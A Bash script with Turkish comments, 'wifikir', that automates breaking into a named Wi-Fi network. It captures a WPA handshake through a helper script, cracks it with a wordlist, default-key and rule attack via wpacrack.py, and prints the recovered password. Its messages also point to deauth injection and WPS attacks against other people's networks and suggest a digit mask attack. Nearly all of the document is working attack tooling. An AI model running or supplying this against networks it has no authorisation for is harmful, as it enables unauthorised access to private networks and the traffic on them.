#!/bin/bash
# wifikir — bir SSID'yi UCTAN UCA kir: TARA -> handshake YAKALA (cift bant) -> KIR -> sifre YAZ.
#   wifikir.sh "SSID" [capture_sn] [wordlist]
# NOT: Mac dahili kart deauth YAPAMAZ -> handshake icin hedef agda bir cihazin (yeniden)
#      baglanmasi gerekir (kendi aginda: cihazi kapat-ac). Akilli aday + default-key + wordlist denenir.
SSID="$1"; SECS="${2:-25}"; WL="${3:-$HOME/rockyou.txt}"
DIR="$(cd "$(dirname "$0")" && pwd)"
PY="${HN_PY:-python3}"
[ -z "$SSID" ] && { echo "Kullanim: wifikir \"SSID\""; exit 1; }

rm -f /tmp/hs_last.pcap /tmp/hs_last.ssid
echo "════════════════════════════════════════"
echo " WIFIKIR // hedef: $SSID"
echo "════════════════════════════════════════"
echo ">> [1/3] Tarama + handshake yakalama (cift bant ~${SECS}sn). Kendi aginsa hedef cihazi KAPAT-AC."
bash "$DIR/mac_handshake.sh" "$SSID" "$SECS" 2>&1 | grep -vE '^\s*$'

if [ ! -s /tmp/hs_last.pcap ]; then
  echo ">> [X] HANDSHAKE YAKALANAMADI."
  echo "       Mac dahili kart deauth atamaz -> hedefte bir cihazin dogal baglanmasi gerekti."
  echo "       KENDI agin: capture sirasinda cihazi kapat-ac, tekrar dene."
  echo "       BASKASININ agi: harici injection adaptoru + Linux kutusu (deauth) ya da WPS gerek."
  exit 2
fi

echo ">> [2/3] Handshake VAR -> kiriliyor (akilli aday + BSSID-default + kural -> wordlist)..."
OUT=$("$PY" "$DIR/wpacrack.py" /tmp/hs_last.pcap "$WL" "$SSID" --smart --defaults --rules 2>/dev/null)
PW=$(printf '%s' "$OUT" | grep -oE "SIFRE BULUNDU: '[^']+'" | sed "s/.*'\(.*\)'/\1/")

echo ">> [3/3] SONUC:"
if [ -n "$PW" ]; then
  echo "╔══════════════════════════════════════╗"
  printf "║  %-36s║\n" "$SSID"
  printf "║  SIFRE: %-30s║\n" "$PW"
  echo "╚══════════════════════════════════════╝"
else
  echo "   Bu wordlist'te bulunamadi. Daha genis liste (KNETS 'WL INDIR') ya da mask dene:"
  echo "   wpacrack.py /tmp/hs_last.pcap - \"$SSID\" --mask '?d?d?d?d?d?d?d?d'"
fi
